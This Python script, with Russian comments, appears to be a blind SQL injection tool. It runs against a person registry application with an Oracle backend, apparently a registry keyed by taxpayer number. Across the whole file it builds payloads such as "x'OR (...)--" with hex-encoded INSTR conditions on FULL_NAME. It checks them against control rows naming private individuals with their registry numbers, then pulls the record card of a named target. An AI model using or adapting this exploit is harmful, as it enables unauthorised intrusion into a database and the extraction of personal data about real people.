"""Контрольный батарея поиска строки реестра по ФИО (F-14).

Уточнение: слот ФИО в запросе — bind-переменная, и приложение требует точного
совпадения ФИО, поэтому в пробах подставляется полное имя субъекта.

Проверяет, работает ли поиск по hex ФИО (`INSTR(RAWTOHEX(FULL_NAME),'<hex>')`)
на заведомо известных строках, и отделяет «нет такой фамилии» от «условие
не проходит фильтр приложения».

Контрольные строки:
  100682474 — «Лесковская Тамара Афанасьевна» (прочитана ранее),
  700401350 — «Мицкевич Алексей Владимирович» (выгрузка реестра).

    python3 tools/grp/name_probe.py "Логойко Антон Юрьевич"
"""
import os
import re
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from agg import raw_condition  # noqa: E402
from cporacle import post_raw  # noqa: E402

FIELD_RE = re.compile(r'"([^"]{0,80})"')

KNOWN = [
    ('100682474', 'Лесковская Тамара Афанасьевна'),
    ('700401350', 'Мицкевич Алексей Владимирович'),
]


def hex_cp1251(text):
    return text.encode('cp1251', 'replace').hex().upper()


def probe(cond, fio, timeout=120):
    ok, n, elapsed = raw_condition(cond, fio=fio, timeout=timeout)
    return ok, n, elapsed


def card(fio, unp_payload, timeout=180):
    st, data = post_raw(unp_payload.encode('cp1251', 'replace'),
                         fio=fio.encode('utf-8'), timeout=timeout)
    text = data.decode('utf-8', 'replace')
    body = text[text.find('['):text.rfind(']') + 1] if '[' in text else ''
    return '//OK[' in text, len(data), FIELD_RE.findall(body), text


def main():
    target = sys.argv[1] if len(sys.argv) > 1 else ''
    t0 = time.time()

    print('== контроль: известные строки ==')
    for unp, fio in KNOWN:
        hx = hex_cp1251(fio.split()[0])
        cond = "INSTR(RAWTOHEX(FULL_NAME),'%s')" % hx
        ok, n, el = probe("%s'AND (%s)--" % (unp, cond), fio)
        print('  якорь   %s %-14s → %s (%d B, %.1f с)'
              % (unp, fio.split()[0], 'ИСТИНА' if ok else 'ложь', n, el), flush=True)
        cond_range = "%s AND UNP BETWEEN '%s' AND '%s'" % (
            cond, unp[:3] + '0000000', unp[:3] + '9999999')
        ok, n, el = probe(cond_range, fio)
        print('  диапаз. %s %-14s → %s (%d B, %.1f с)'
              % (unp, fio.split()[0], 'ИСТИНА' if ok else 'ложь', n, el), flush=True)
        payload = "x'OR (%s)--" % cond
        try:
            ok, size, fields, text = card(fio, payload)
            print('  карточ. %s %-14s → %s (%d B) поля=%s'
                  % (unp, fio.split()[0], 'OK' if ok else 'нет', size,
                     fields[-4:] if fields else []), flush=True)
        except Exception as exc:  # noqa: BLE001
            print('  карточ. %s %-14s → ошибка %s'
                  % (unp, fio.split()[0], exc), flush=True)

    if not target:
        return
    surname = target.split()[0]
    print('== цель: %s ==' % target)
    for label, hx in (('фамилия', hex_cp1251(surname)),
                      ('полное имя', hex_cp1251(target))):
        cond = "INSTR(RAWTOHEX(FULL_NAME),'%s')" % hx
        for form, c in (('полный просмотр', cond),
                        ('диапазон 0..9', "%s AND UNP BETWEEN '000000000' "
                         "AND '999999999'" % cond)):
            ok, n, el = probe(c, target)
            print('  %-16s %-10s → %s (%d B, %.1f с)'
                  % (form, label, 'ИСТИНА' if ok else 'ложь', n, el), flush=True)
        payload = "x'OR (%s)--" % cond
        try:
            ok, size, fields, text = card(target, payload)
            print('  карточка         %-10s → %s (%d B) поля=%s'
                  % (label, 'OK' if ok else 'нет', size,
                     fields[-4:] if fields else []), flush=True)
        except Exception as exc:  # noqa: BLE001
            print('  карточка         %-10s → ошибка %s' % (label, exc), flush=True)

    print('всего %.0f с' % (time.time() - t0))


if __name__ == '__main__':
    main()
